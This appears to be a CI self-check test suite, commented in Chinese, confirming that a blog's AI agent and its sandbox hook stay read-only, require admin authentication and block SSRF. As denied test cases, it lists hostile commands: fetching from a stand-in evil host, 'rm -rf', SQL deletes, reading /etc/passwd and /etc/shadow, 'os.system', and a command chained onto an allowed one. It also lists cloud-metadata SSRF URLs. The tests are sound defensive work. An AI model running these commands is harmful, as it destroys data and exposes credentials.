#!/usr/bin/env python3
"""
AI 零写库安全红线 & 只读 Agentic-SAG2 契约自检（CI 必跑）

验证目标：
1. 后台 Agent 100% 物理级只读：
   - execute_sql.py 与 call_api.py 已彻底删除，skills/ 下零写/改/删业务技能模块；
   - registry.build_all_tools("admin") 与 build_all_tools("super_admin") 仅暴露 4 个只读 SAG2 工具；
   - registry.dispatch 拒绝 execute_sql、call_api 及任何写类技能（即使 role="super_admin"）。
2. 独立只读沙箱 PreToolUse 安全钩子（sandbox/sandbox_server.py）：
   - strict_readonly_guard 100% 拦截 Write / Edit / MultiEdit / NotebookEdit / WebFetch / WebSearch /
     危险 Bash（rm / curl POST / wget / sqlite3 / env / 管道重定向 / Python 文件网络 I/O）与越界 Read；
   - 允许白名单内的只读 SAG2 MCP 工具、语料目录内 Read/Grep/Glob 与无副作用 `python3 -I -c` 纯数值验算。
3. SAG2 检索引擎只读契约（backend/app/services/sag2/sag2_retriever.py）：
   - 强制 `?mode=ro` + `PRAGMA query_only = ON`，实测在只读连接上写表立即抛 sqlite3.OperationalError；
   - `JEV_MODEL == "jev-1.13-free"` 硬锁定，零 SQLAlchemy/FastAPI 依赖（独立容器可直拷运行）。
4. 后台 Agent 路由鉴权契约（backend/app/api/v1/agent.py）：
   - `/api/v1/agent/*` 下每一条路由均强制挂载 `get_current_admin` 依赖。
5. 前台小魄罗（backend/app/services/arag_agent.py & backend/app/api/v1/chat.py）：
   - 仅暴露公共只读 SAG2 工具 + 公共导航工具，绝不暴露 `sag2_site_analytics` 或写操作；
   - 零 `/#/` Hash 旧链接，`_has_citation` 完整识别 `/articles/`、`/hotspots/`、`/prompts/`、`/forum/`。

跑法：
    python3 backend/scripts/selfcheck_skills.py
只读、零外部网络依赖、无需提前连接生产数据库。
"""

from __future__ import annotations

import ast
import asyncio
import importlib.util
import sqlite3
import sys
import tempfile
import unittest
from pathlib import Path
from typing import Set

# 兼容本地（backend/scripts/）与容器（/app/scripts/）两种执行位置
BACKEND = Path(__file__).resolve().parent.parent
if not (BACKEND / "app" / "main.py").exists():
    for candidate in (Path("/app"), Path.cwd()):
        if (candidate / "app" / "main.py").exists():
            BACKEND = candidate
            break
REPO_ROOT = BACKEND.parent
if str(BACKEND) not in sys.path:
    sys.path.insert(0, str(BACKEND))
print(f"后端根目录: {BACKEND}")

import app.main  # noqa: F401,E402
from fastapi.routing import APIRoute  # noqa: E402
from app.core.deps import get_current_admin  # noqa: E402
from app.services.agent import registry  # noqa: E402

EXPECTED_ADMIN_READONLY_TOOLS: Set[str] = {
    "sag2_search",
    "sag2_read_document",
    "sag2_corpus_map",
    "sag2_site_analytics",
}

FORBIDDEN_TOOL_PREFIXES = (
    "create_",
    "update_",
    "delete_",
    "manage_",
    "batch_",
    "review_",
    "freeze_",
    "run_",
    "reply_",
    "fix_",
    "generate_",
    "execute_",
    "call_",
)


def _load_sandbox_module():
    sandbox_file = REPO_ROOT / "sandbox" / "sandbox_server.py"
    if not sandbox_file.exists():
        raise FileNotFoundError(f"缺少沙箱服务端文件: {sandbox_file}")
    spec = importlib.util.spec_from_file_location("sandbox_server_selfcheck", sandbox_file)
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    spec.loader.exec_module(mod)
    return mod


def _iter_dependant_calls(dependant) -> Set[object]:
    calls: Set[object] = set()
    if dependant is None:
        return calls
    if getattr(dependant, "call", None) is not None:
        calls.add(dependant.call)
    for sub in getattr(dependant, "dependencies", None) or []:
        calls |= _iter_dependant_calls(sub)
    return calls


# ------------------------------------------------------------------ #
#  1. 后台 Agent 零写库契约
# ------------------------------------------------------------------ #


class TestZeroWriteToolsContract(unittest.TestCase):
    def test_dangerous_tool_files_permanently_deleted(self):
        tools_dir = BACKEND / "app" / "services" / "agent" / "tools"
        skills_dir = BACKEND / "app" / "services" / "agent" / "skills"

        self.assertFalse(
            (tools_dir / "execute_sql.py").exists(),
            "安全红线违规：execute_sql.py 必须彻底删除",
        )
        self.assertFalse(
            (tools_dir / "call_api.py").exists(),
            "安全红线违规：call_api.py 必须彻底删除",
        )
        skill_files = [
            p.name for p in skills_dir.glob("*.py") if p.name != "__init__.py"
        ]
        self.assertEqual(
            skill_files,
            [],
            f"安全红线违规：agent/skills/ 中仍残留写业务技能文件: {skill_files}",
        )

    def test_registry_exposes_only_four_readonly_sag2_tools(self):
        for role in ("admin", "super_admin"):
            tools = registry.build_all_tools(role)
            names = [t["function"]["name"] for t in tools]
            self.assertEqual(len(names), len(set(names)), f"role={role} 存在重复工具名")
            self.assertEqual(
                set(names),
                EXPECTED_ADMIN_READONLY_TOOLS,
                f"role={role} 工具集合必须严格等于 4 个只读 SAG2 工具，实际: {names}",
            )
            for name in names:
                self.assertNotEqual(name, "execute_sql")
                self.assertNotEqual(name, "call_api")
                for bad_prefix in FORBIDDEN_TOOL_PREFIXES:
                    self.assertFalse(
                        name.startswith(bad_prefix),
                        f"禁止向 AI 暴露写/变更前缀工具: {name}",
                    )

    def test_dispatch_hard_blocks_sql_api_and_write_skills(self):
        blocked_names = [
            "execute_sql",
            "call_api",
            "manage_article",
            "manage_hotspot",
            "manage_user",
            "update_settings",
            "batch_update_articles",
            "delete_article",
        ]
        for tool_name in blocked_names:
            result, _kind = asyncio.run(
                registry.dispatch(tool_name, {"sql": "DELETE FROM articles"}, "t", None, role="super_admin")
            )
            self.assertFalse(
                result.get("ok", True),
                f"安全红线违规：super_admin 调用 {tool_name} 必须被硬拦截",
            )


# ------------------------------------------------------------------ #
#  2. SAG2 检索引擎物理只读与独立性契约
# ------------------------------------------------------------------ #


class TestSag2ReadOnlyContract(unittest.TestCase):
    def test_retriever_enforces_mode_ro_query_only_and_standalone(self):
        retriever_path = BACKEND / "app" / "services" / "sag2" / "sag2_retriever.py"
        self.assertTrue(retriever_path.exists(), f"缺少 SAG2 检索引擎: {retriever_path}")
        src = retriever_path.read_text(encoding="utf-8")

        self.assertIn("mode=ro", src, "sag2_retriever.py 必须使用 SQLite URI ?mode=ro 只读打开")
        self.assertIn("query_only", src, "sag2_retriever.py 必须执行 PRAGMA query_only = ON")
        self.assertIn("jev-1.13-free", src, "sag2_retriever.py 必须硬锁 JEV_MODEL = 'jev-1.13-free'")

        # 确认独立性：零 SQLAlchemy / FastAPI 导入，便于沙箱容器独立拷贝
        tree = ast.parse(src)
        imported: Set[str] = set()
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for alias in node.names:
                    imported.add(alias.name.split(".")[0])
            elif isinstance(node, ast.ImportFrom) and node.module:
                imported.add(node.module.split(".")[0])
        for forbidden_dep in ("sqlalchemy", "fastapi", "starlette", "app"):
            self.assertNotIn(
                forbidden_dep,
                imported,
                f"sag2_retriever.py 必须保持轻量独立，禁止导入 {forbidden_dep}",
            )

    def test_readonly_sqlite_connection_rejects_writes(self):
        from app.services.sag2 import sag2_retriever

        self.assertEqual(sag2_retriever.JEV_MODEL, "jev-1.13-free")

        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / "sag2_corpus.db"
            conn_w = sqlite3.connect(str(db_path))
            conn_w.execute("CREATE TABLE probe (id INTEGER PRIMARY KEY, val TEXT)")
            conn_w.execute("INSERT INTO probe(val) VALUES ('ok')")
            conn_w.commit()
            conn_w.close()

            conn_ro = sag2_retriever._open_readonly_db(db_path)
            try:
                self.assertEqual(conn_ro.execute("SELECT val FROM probe").fetchone()[0], "ok")
                with self.assertRaises(sqlite3.OperationalError):
                    conn_ro.execute("INSERT INTO probe(val) VALUES ('hack')")
                with self.assertRaises(sqlite3.OperationalError):
                    conn_ro.execute("CREATE TABLE hacked (x INT)")
            finally:
                conn_ro.close()


# ------------------------------------------------------------------ #
#  3. 沙箱 PreToolUse 安全钩子契约
# ------------------------------------------------------------------ #


class TestSandboxReadOnlyGuard(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.sandbox = _load_sandbox_module()

    def _decision(self, tool_name: str, tool_input: dict | None = None) -> str:
        res = asyncio.run(
            self.sandbox.strict_readonly_guard(
                {"tool_name": tool_name, "tool_input": tool_input or {}}
            )
        )
        return res["hookSpecificOutput"]["permissionDecision"]

    def test_denies_all_write_edit_network_and_dangerous_bash(self):
        denied_cases = [
            ("Write", {"file_path": "/workspace/corpus/a.md", "content": "x"}),
            ("Edit", {"file_path": "/workspace/corpus/a.md", "old_string": "a", "new_string": "b"}),
            ("MultiEdit", {"file_path": "/workspace/corpus/a.md"}),
            ("NotebookEdit", {"notebook_path": "/tmp/a.ipynb"}),
            ("WebFetch", {"url": "https://example.com"}),
            ("WebSearch", {"query": "secrets"}),
            ("Task", {"prompt": "bypass"}),
            ("execute_sql", {"sql": "SELECT 1"}),
            ("call_api", {"method": "POST", "path": "/articles"}),
            ("Bash", {"command": "rm -rf /tmp/foo"}),
            ("Bash", {"command": "curl -X POST http://qianxi-blog:7860/api/v1/articles -d '{}'"}),
            ("Bash", {"command": "wget https://evil.example/a.sh"}),
            ("Bash", {"command": "sqlite3 /data/blog.db 'DELETE FROM articles'"}),
            ("Bash", {"command": "env"}),
            ("Bash", {"command": "cat /etc/passwd"}),
            ("Bash", {"command": "python3 -I -c \"open('/tmp/x','w').write('1')\""}),
            ("Bash", {"command": "python3 -I -c \"import os; os.system('id')\""}),
            ("Bash", {"command": "python3 -I -c \"import urllib.request\""}),
            ("Bash", {"command": "python3 -I -c \"print(1)\" && rm -rf /tmp/x"}),
            ("Read", {"file_path": "/etc/passwd"}),
            ("Read", {"file_path": "/data/blog.db"}),
            ("Read", {"file_path": "/workspace/corpus/../../etc/shadow"}),
            ("UnknownCustomTool", {"x": 1}),
        ]
        for tool_name, tool_input in denied_cases:
            self.assertEqual(
                self._decision(tool_name, tool_input),
                "deny",
                f"PreToolUse 钩子必须拒绝 {tool_name}({tool_input})",
            )

    def test_allows_whitelisted_readonly_tools(self):
        allowed_cases = [
            ("mcp__sag2__sag2_search", {"question": "DeepSeek KV-Cache"}),
            ("mcp__sag2__sag2_read_document", {"doc_type": "hotspot", "doc_id": "1"}),
            ("mcp__sag2__sag2_corpus_map", {"category": "AI模型"}),
            ("mcp__sag2__sag2_site_analytics", {}),
            ("mcp__sag2__web_search_live", {"query": "DeepSeek R2", "count": 5}),
            ("mcp__sag2__web_fetch_url", {"url": "https://arxiv.org/abs/2501.00001"}),
            ("Read", {"file_path": "/workspace/corpus/docs/articles/1.md"}),
            ("Grep", {"path": "/workspace/corpus/docs", "pattern": "KV-Cache"}),
            ("Glob", {"path": "/workspace/corpus/docs", "pattern": "**/*.md"}),
            ("Bash", {"command": "python3 -I -c \"print(round(sum([88, 92, 95]) / 3, 2))\""}),
        ]
        for tool_name, tool_input in allowed_cases:
            self.assertEqual(
                self._decision(tool_name, tool_input),
                "allow",
                f"PreToolUse 钩子应放行安全只读调用 {tool_name}({tool_input})",
            )

    def test_sandbox_v4_schema_and_context_limit(self):
        req = self.sandbox.SandboxQueryRequest(
            query="测试问题",
            enable_thinking=True,
            enable_web_search=True,
            attachments_context=[{"filename": "note.md", "kind": "document", "extracted_text": "hello"}],
        )
        self.assertTrue(req.enable_thinking)
        self.assertTrue(req.enable_web_search)
        self.assertEqual(len(req.attachments_context), 1)
        self.assertEqual(self.sandbox.MAX_CONTEXT_TOKENS, 500_000)


# ------------------------------------------------------------------ #
#  4. 后台 Agent 路由管理员鉴权与内网代理令牌契约
# ------------------------------------------------------------------ #


class TestAdminAgentRouteAuth(unittest.TestCase):
    def test_agent_routes_enforce_admin_or_sandbox_internal_token(self):
        from fastapi import HTTPException
        from app.api.v1.agent import verify_sandbox_internal_token
        from app.services.agent.service import validate_public_http_url
        import os

        agent_routes = [
            r
            for r in app.main.app.routes
            if isinstance(r, APIRoute) and r.path.startswith("/api/v1/agent")
        ]
        self.assertGreaterEqual(len(agent_routes), 7, "未检测到完整的 /api/v1/agent 路由组")

        public_routes = [r for r in agent_routes if not r.path.startswith("/api/v1/agent/internal/")]
        internal_routes = [r for r in agent_routes if r.path.startswith("/api/v1/agent/internal/")]

        self.assertGreaterEqual(len(public_routes), 5, "缺少公开管理后台 Agent 路由")
        self.assertEqual(
            {r.path for r in internal_routes},
            {"/api/v1/agent/internal/web-search", "/api/v1/agent/internal/web-fetch"},
            "内网代理路由集合必须严格限定为 web-search 与 web-fetch",
        )

        missing_admin_auth = []
        for route in public_routes:
            deps = _iter_dependant_calls(route.dependant)
            if get_current_admin not in deps:
                missing_admin_auth.append(f"{','.join(sorted(route.methods))} {route.path}")
        self.assertEqual(
            missing_admin_auth,
            [],
            f"安全红线违规：以下公开 /api/v1/agent 路由缺少 get_current_admin 鉴权: {missing_admin_auth}",
        )

        missing_sandbox_auth = []
        for route in internal_routes:
            deps = _iter_dependant_calls(route.dependant)
            if verify_sandbox_internal_token not in deps:
                missing_sandbox_auth.append(f"{','.join(sorted(route.methods))} {route.path}")
        self.assertEqual(
            missing_sandbox_auth,
            [],
            f"安全红线违规：以下内网代理路由缺少 verify_sandbox_internal_token (X-Sandbox-Token) 鉴权: {missing_sandbox_auth}",
        )

        # 验证 X-Sandbox-Token fail-closed 行为（未配置 503，错误/缺失 401，匹配放行）
        old_tok = os.environ.get("SANDBOX_INTERNAL_TOKEN")
        try:
            os.environ.pop("SANDBOX_INTERNAL_TOKEN", None)
            with self.assertRaises(HTTPException) as ctx_503:
                verify_sandbox_internal_token(x_sandbox_token="any", authorization=None)
            self.assertEqual(ctx_503.exception.status_code, 503)

            os.environ["SANDBOX_INTERNAL_TOKEN"] = "unit-test-secret-token"
            with self.assertRaises(HTTPException) as ctx_401_missing:
                verify_sandbox_internal_token(x_sandbox_token=None, authorization=None)
            self.assertEqual(ctx_401_missing.exception.status_code, 401)

            with self.assertRaises(HTTPException) as ctx_401_wrong:
                verify_sandbox_internal_token(x_sandbox_token="wrong-token", authorization=None)
            self.assertEqual(ctx_401_wrong.exception.status_code, 401)

            # 正确令牌放行
            verify_sandbox_internal_token(x_sandbox_token="unit-test-secret-token", authorization=None)
        finally:
            if old_tok is not None:
                os.environ["SANDBOX_INTERNAL_TOKEN"] = old_tok
            else:
                os.environ.pop("SANDBOX_INTERNAL_TOKEN", None)

        # 验证内网 web-fetch SSRF 拦截
        for bad_url in (
            "http://127.0.0.1:8000/health",
            "http://localhost/admin",
            "http://169.254.169.254/latest/meta-data/",
            "http://10.0.0.1/",
            "http://192.168.1.1/",
            "http://qianxi-blog:7860/health",
            "file:///etc/passwd",
        ):
            with self.assertRaises(ValueError, msg=f"SSRF 校验必须拦截 {bad_url}"):
                validate_public_http_url(bad_url)


# ------------------------------------------------------------------ #
#  5. 前台小魄罗公共只读 SAG2 契约
# ------------------------------------------------------------------ #


class TestAragReadOnlyContract(unittest.TestCase):
    def test_public_sag2_tools_registered_without_admin_analytics(self):
        from app.services.arag_agent import _build_tools

        names = {t.name for t in _build_tools()}
        for expected in (
            "sag2_search",
            "sag2_read_document",
            "sag2_corpus_map",
            "list_latest_content",
            "list_popular_content",
            "get_site_facts",
        ):
            self.assertIn(expected, names, f"前台小魄罗缺少只读工具: {expected}")

        for forbidden in ("sag2_site_analytics", "execute_sql", "call_api", "delete_article", "update_settings"):
            self.assertNotIn(forbidden, names, f"前台小魄罗严禁暴露工具: {forbidden}")

    def test_arag_source_is_readonly_and_zero_hash_urls(self):
        import app.services.arag_agent as mod

        src = Path(mod.__file__).read_text(encoding="utf-8")
        for hit in ("db.add(", "db.delete(", "await db.commit", "/#/"):
            self.assertNotIn(
                hit,
                src,
                f"arag_agent.py 出现禁止模式 {hit}（必须 100% 只读且使用 BrowserRouter 路径）",
            )

    def test_chat_has_citation_recognizes_browser_router_paths(self):
        from app.api.v1.chat import _has_citation

        for sample in (
            "参考：[某篇热点](/hotspots/42)",
            "详见 /articles/sag2-guide",
            "推荐模板 /prompts/7",
            "社区讨论 /forum/threads/19",
            "原文 https://blog.qianxi7988.me/hotspots/1",
        ):
            self.assertTrue(_has_citation(sample), f"_has_citation 应识别引用: {sample}")
        self.assertFalse(_has_citation("这是一段没有站内链接的纯闲聊回答"))


if __name__ == "__main__":
    print(f"只读 Agent 工具: {sorted(EXPECTED_ADMIN_READONLY_TOOLS)}\n")
    suite = unittest.defaultTestLoader.loadTestsFromModule(sys.modules[__name__])
    result = unittest.TextTestRunner(verbosity=2).run(suite)
    sys.exit(0 if result.wasSuccessful() else 1)